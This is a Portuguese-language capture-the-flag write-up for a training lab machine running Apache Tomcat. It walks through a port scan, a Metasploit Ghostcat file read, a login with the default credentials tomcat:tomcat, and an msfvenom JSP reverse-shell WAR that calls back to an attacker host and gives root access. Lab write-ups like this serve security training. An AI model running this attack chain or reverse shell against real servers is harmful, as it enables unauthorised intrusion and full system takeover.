# Maq119 - Gato Tom — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** WEB Hacking Nível Fácil
- **Alvo:** `192.168.10.119`
- **Data:** 10/02/2026 *(extraída do timestamp de loot do Metasploit)*

---

## 1. Reconhecimento e Varredura

Comecei verificando as portas abertas:

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 5.5p1 Debian 6+squeeze5 (protocol 2.0)
80/tcp   open  http    Apache httpd 2.2.16 ((Debian))
111/tcp  open  rpcbind 2 (RPC #100000)
8009/tcp open  ajp13   Apache Jserv (Protocol v1.3)
8080/tcp open  http    Apache Tomcat/Coyote JSP engine 1.1
```

## 2. Verificação Ghostcat (AJP13) e Força Bruta no Tomcat

Pela presença da porta `8009` (`ajp13`), testei a vulnerabilidade **Ghostcat** via Metasploit:

```text
use auxiliary/admin/http/tomcat_ghostcat
set RHOSTS 192.168.10.119
run
```

A vulnerabilidade foi confirmada com a leitura de `/WEB-INF/web.xml` (salvo em loot em `2026-02-10 11:05:06`).

Em seguida, testei credenciais padrão no gerenciador do Tomcat:

```text
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 192.168.10.119
set RPORT 8080
run
```

```text
[+] 192.168.10.119:8080 - Login Successful: tomcat:tomcat
```

Com o `gobuster`, confirmei o diretório `/manager/`:

```bash
gobuster dir -u http://192.168.10.119:8080/ -w /usr/share/wordlists/dirb/common.txt
```

## 3. Exploração (Upload de `.war`) e Captura da Flag

Autenticado em `http://192.168.10.119:8080/manager/` com `tomcat:tomcat`, gerei uma *reverse shell* em formato `.war` com o `msfvenom`:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=192.168.100.2 LPORT=4455 -f war > shell.war
```

Enviei o arquivo pelo painel, acionei a rota correspondente e obtive shell diretamente como `root`. Localizei e li a flag em `/root/flag.txt`:

- **Flag:** `<FLAG_REDACTED>`
